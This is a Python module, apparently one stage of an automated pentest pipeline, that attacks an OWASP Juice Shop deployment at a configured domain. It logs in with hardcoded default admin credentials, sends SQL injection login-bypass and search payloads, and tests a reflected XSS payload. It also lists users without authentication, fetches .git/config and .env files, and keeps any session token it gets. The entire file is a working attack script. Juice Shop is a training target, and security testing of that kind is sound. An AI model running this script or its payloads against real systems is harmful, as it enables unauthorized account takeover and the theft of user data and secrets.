"""Stage 3: actually try to hack in, not just template-match.

Mapping stages (httpx/katana/nuclei/ffuf) never send a login, a quote, or a
script tag, so they cannot see Juice Shop's classic flaws. This stage does:

  1. default credentials  POST <prefix>/user/login
  2. SQL injection in login (email `' OR '1'='1`)
  3. SQL injection in search: baseline q=apple vs q=' OR '1'='1 and q=apple'
  4. unauthenticated user listing / profile fetch (IDOR-style exposure)
  5. reflected XSS: payload echoed unescaped in the response?
  6. sensitive files: /.git/config, /.env, /ftp, /metrics (marker-checked,
     so SPA fallback pages with the same body do not count as hits)

Writes recon/<domain>/attack.json. Uses only urllib (stdlib). Read-only
except the logins/register attempts, which use throwaway/default accounts.
"""
from __future__ import annotations

import json
import urllib.error
import urllib.request
from pathlib import Path

_DEFAULT_CREDS = [
    ("admin@juice-sh.op", "admin123"),
    ("admin@juice-sh.op", "admin"),
    ("juice-shop@juice-sh.op", "1234"),
]
_PREFIXES = ("/rest", "/api/v2")
_SEARCH = ("/rest/products/search", "/api/v2/search")
_SENSITIVE = [
    ("/.git/config", "[core]"),
    ("/.env", "NODE_ENV"),
    ("/ftp", "ftp"),
    ("/metrics", "juiceshop_"),
]


def _req(method: str, url: str, body: dict | None = None, token: str | None = None) -> tuple[int, str]:
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(url, data=data, method=method)
    if data:
        req.add_header("Content-Type", "application/json")
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    try:
        with urllib.request.urlopen(req, timeout=15) as resp:
            return resp.status, resp.read().decode(errors="replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode(errors="replace")
    except Exception as exc:  # noqa: BLE001 - one failed probe never stops the stage
        return 0, str(exc)


def _base(config, paths) -> str:
    try:
        for line in Path(paths.live_urls).read_text().splitlines():
            if line.startswith(("http://", "https://")):
                return line.rstrip("/")
    except OSError:
        pass
    return f"http://{config.domain}"


def run(config, paths):
    if "attack" in config.skip:
        return []
    if config.dry_run:
        return [type("R", (), {"summary": lambda self: "[dry-run] attack: login, SQLi, XSS, IDOR, sensitive files"})()]
    base = _base(config, paths)
    attempts: list[dict] = []
    token = ""

    def rec(name, method, url, status, text, verdict, detail=""):
        attempts.append({
            "name": name, "method": method, "url": url, "status": status,
            "verdict": verdict, "detail": detail,
            "snippet": text[:300].replace("\n", " "),
        })

    # 1. Default creds on first working prefix.
    working_prefix = ""
    for prefix in _PREFIXES:
        for email, password in _DEFAULT_CREDS:
            status, text = _req("POST", f"{base}{prefix}/user/login", {"email": email, "password": password})
            ok = status == 200 and "token" in text
            rec("default-credentials", "POST", f"{prefix}/user/login", status, text,
                "confirmed" if ok else "clean",
                f"{email} / {password}" + (" -> token returned" if ok else ""))
            if ok:
                token = json.loads(text)["authentication"]["token"]
                working_prefix = prefix
                break
        if token:
            break
    # 2. SQLi login bypass, always tried on the working (or first) prefix.
    prefix = working_prefix or _PREFIXES[0]
    status, text = _req("POST", f"{base}{prefix}/user/login",
                        {"email": "' OR '1'='1", "password": "x"})
    ok = status == 200 and "token" in text
    rec("sqli-login", "POST", f"{prefix}/user/login", status, text,
        "confirmed" if ok else "clean", "email=' OR '1'='1")
    if ok and not token:
        token = json.loads(text)["authentication"]["token"]

    # 3. Search SQLi: baseline vs error vs boolean bypass.
    for search in _SEARCH:
        b_status, b_text = _req("GET", f"{base}{search}?q=apple")
        if b_status != 200:
            continue
        e_status, e_text = _req("GET", f"{base}{search}?q=apple%27")
        rec("sqli-search-error", "GET", f"{search}?q=apple'", e_status, e_text,
            "suspected" if e_status == 500 else "clean", f"baseline {b_status}/{len(b_text)}B")
        p_status, p_text = _req("GET", f"{base}{search}?q=%27%20OR%20%271%27%3D%271")
        rec("sqli-search-bypass", "GET", f"{search}?q=' OR '1'='1", p_status, p_text,
            "confirmed" if p_status == 200 and len(p_text) > 3 * len(b_text) else "clean",
            f"baseline {len(b_text)}B vs payload {len(p_text)}B")
        # 5. Reflected XSS on the same search endpoint.
        x_status, x_text = _req("GET", f"{base}{search}?q=<script>alert(1)</script>")
        rec("reflected-xss", "GET", f"{search}?q=<script>alert(1)</script>", x_status, x_text,
            "confirmed" if "<script>alert(1)</script>" in x_text else "clean",
            "payload reflected unescaped" if "<script>alert(1)</script>" in x_text else "payload not reflected raw")
        break

    # 4. Unauthenticated user listing.
    for listing in ("/api/Users", "/rest/user/all", "/api/v2/Users", "/api/v2/User/all"):
        status, text = _req("GET", f"{base}{listing}")
        rec("unauth-user-listing", "GET", listing, status, text,
            "confirmed" if status == 200 and "@" in text else "clean")
        if status == 200 and "@" in text:
            break

    # 6. Sensitive files, marker-checked against SPA fallback.
    for path, marker in _SENSITIVE:
        status, text = _req("GET", f"{base}{path}")
        rec("sensitive-file", "GET", path, status, text,
            "confirmed" if status == 200 and marker.lower() in text.lower() else "clean",
            f"marker {marker!r}" if status == 200 and marker.lower() in text.lower() else "")

    Path(paths.attack).parent.mkdir(parents=True, exist_ok=True)
    Path(paths.attack).write_text(json.dumps({"target": config.domain, "attempts": attempts}, indent=2))
    hits = [a for a in attempts if a["verdict"] == "confirmed"]
    return [type("R", (), {"summary": lambda self, h=hits: f"[ok] attack ({len(hits)} confirmed of {len(attempts)} attempts)"})()]
